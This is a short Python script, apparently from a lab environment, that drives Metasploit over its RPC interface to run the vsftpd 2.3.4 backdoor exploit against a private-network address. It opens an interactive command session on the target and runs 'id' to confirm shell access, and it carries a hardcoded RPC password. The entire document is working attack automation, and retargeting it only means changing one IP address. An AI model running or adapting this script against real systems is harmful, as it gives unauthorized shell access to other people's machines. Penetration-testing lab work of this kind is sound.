import sys, time
sys.path.insert(0, "/home/kali/rl-lab-reel")
from pymetasploit3.msfrpc import MsfRpcClient

TARGET = "192.168.56.11"
c = MsfRpcClient("labpass123", port=55553, ssl=True)
before = set(c.sessions.list.keys())

console = c.consoles.console()
print("console cid:", console.cid)

def run(cmd, wait=1):
    console.write(cmd + chr(10))
    time.sleep(wait)
    out = ""
    for _ in range(30):
        r = console.read()
        out += r.get("data", "")
        if not r.get("busy", False):
            break
        time.sleep(1)
    return out

run("use exploit/unix/ftp/vsftpd_234_backdoor")
run("set RHOSTS " + TARGET)
run("set PAYLOAD cmd/unix/interact")
out = run("run -z", wait=2)
print("----- SORTIE run -----")
print(out[-600:])

new = set(c.sessions.list.keys()) - before
print(">>> nouvelles sessions:", new)
if new:
    sid = list(new)[0]
    sess = c.sessions.session(sid)
    sess.write("id" + chr(10))
    time.sleep(2)
    print("SORTIE id:", repr(sess.read()))
c.consoles.destroy(console.cid)
